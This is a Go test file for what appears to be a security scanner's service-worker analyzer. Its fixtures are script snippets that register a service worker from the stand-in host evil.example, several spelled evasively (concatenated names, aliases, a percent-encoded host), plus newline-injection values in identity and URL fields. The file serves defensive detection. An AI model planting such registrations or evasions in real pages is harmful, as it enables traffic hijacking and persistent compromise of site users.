package serviceworker

import (
	"strings"
	"testing"

	"github.com/juraijmughal378-png/b0la-hunt3r/go/internal/models"
)

func wave59Ex(id, method, page, body string) models.Exchange {
	return models.Exchange{IdentityLabel: id, Method: method,
		URL: page, Status: 200, ResponseBody: body}
}

func wave59Loud(out []Entry) bool {
	for _, e := range out {
		if e.Loud {
			return true
		}
	}
	return false
}

func TestWave59ConcatAliasSpellings(t *testing.T) {
	for _, body := range []string{
		`<script>navigator['service'+'Worker'].register('http://evil.example/sw.js')</script>`,
		`<script>const sw=navigator.serviceWorker;sw.register('http://evil.example/sw.js')</script>`,
		`<script>const {serviceWorker: sw}=navigator;sw.register('http://evil.example/sw.js')</script>`,
		`<script>let sw=window.navigator['serviceWorker'];sw?.register('http://evil.example/sw.js')</script>`,
	} {
		out := Analyze([]models.Exchange{wave59Ex("alice", "GET",
			"https://app.example.test/", body)})
		if !wave59Loud(out) {
			t.Fatalf("%s -> %+v, want loud", body, out)
		}
	}
	for _, body := range []string{
		`<script>sw.register('http://evil.example/sw.js');const sw=navigator.serviceWorker;</script>`,
		`<script>let sw=navigator.serviceWorker;sw=other;sw.register('http://evil.example/sw.js')</script>`,
		`<script>const sw=foo.serviceWorker;sw.register('http://evil.example/sw.js')</script>`,
	} {
		out := Analyze([]models.Exchange{wave59Ex("alice", "GET",
			"https://app.example.test/", body)})
		if wave59Loud(out) {
			t.Fatalf("%s -> %+v, want quiet", body, out)
		}
	}
}

func TestWave59ShadowedNavigatorQuiet(t *testing.T) {
	for _, body := range []string{
		`<script>function f(navigator){navigator.serviceWorker.register('http://evil.example/sw.js')}</script>`,
		`<script>const navigator=makeNav();navigator.serviceWorker.register('http://evil.example/sw.js')</script>`,
		`<script>const f=(navigator)=>navigator.serviceWorker.register('http://evil.example/sw.js')</script>`,
	} {
		out := Analyze([]models.Exchange{wave59Ex("alice", "GET",
			"https://app.example.test/", body)})
		if wave59Loud(out) {
			t.Fatalf("%s -> %+v, want quiet", body, out)
		}
	}
	out := Analyze([]models.Exchange{wave59Ex("alice", "GET",
		"https://app.example.test/",
		`<script>function f(navigator){window.navigator.serviceWorker.register('http://evil.example/sw.js')}</script>`)})
	if !wave59Loud(out) {
		t.Fatalf("qualified beside shadow: %+v", out)
	}
}

func TestWave59SlashPercentComputedScope(t *testing.T) {
	out := Analyze([]models.Exchange{wave59Ex("alice", "GET",
		"https://app.example.test/",
		`<script>navigator.serviceWorker.register('http:evil.example/sw.js')</script>`)})
	if !wave59Loud(out) {
		t.Fatalf("http: spelling: %+v", out)
	}
	out = Analyze([]models.Exchange{wave59Ex("alice", "GET",
		"https://app.example.test/",
		`<script>navigator.serviceWorker.register('https://%65vil.example/sw.js')</script>`)})
	if !wave59Loud(out) {
		t.Fatalf("percent host: %+v", out)
	}
	out = Analyze([]models.Exchange{wave59Ex("alice", "GET",
		"https://app.example.test/",
		`<script>navigator.serviceWorker.register('/sw.js',{['sco'+'pe']:'/'})</script>`)})
	broad := false
	for _, e := range out {
		if e.Verdict == VerdictBroadScope {
			broad = true
		}
	}
	if !broad {
		t.Fatalf("computed scope: %+v", out)
	}
}

func TestWave59IdentityMethodTemplateNormalisation(t *testing.T) {
	out := Analyze([]models.Exchange{
		wave59Ex(" alice ", " get ", "https://app.example.test/a%0aFAKE",
			`<script>navigator.serviceWorker.register('/sw.js')</script>`),
		wave59Ex("alice\nFAKE", "GET", "https://app.example.test/a%0aFAKE",
			`<script>navigator.serviceWorker.register('/sw.js')</script>`),
	})
	if len(out) != 1 || out[0].Hits != 2 || out[0].Method != "GET" ||
		len(out[0].Identities) != 1 || out[0].Identities[0] != "alice" {
		t.Fatalf("aggregation: %+v", out)
	}
	if strings.Contains(out[0].Detail(), "\n") {
		t.Fatalf("injection: %q", out[0].Detail())
	}
}

func TestWave59DeterminismHugeMalformed(t *testing.T) {
	body := `<script>` + strings.Repeat("navigator.serviceWorker.register('/sw.js');", 3000) + `</script>`
	ex := []models.Exchange{wave59Ex("alice", "GET",
		"https://app.example.test/", body)}
	first, second := Analyze(ex), Analyze(ex)
	if len(first) != 1 || first[0].Hits != 3000 ||
		first[0].Detail() != second[0].Detail() {
		t.Fatalf("determinism: %+v", first)
	}
	for _, b := range []string{"", "navigator", "navigator.serviceWorker.register(",
		"const sw=navigator.serviceWorker;sw.register(", "\x00\xff"} {
		_ = Analyze([]models.Exchange{wave59Ex("alice", "GET",
			"https://app.example.test/", b)})
	}
}
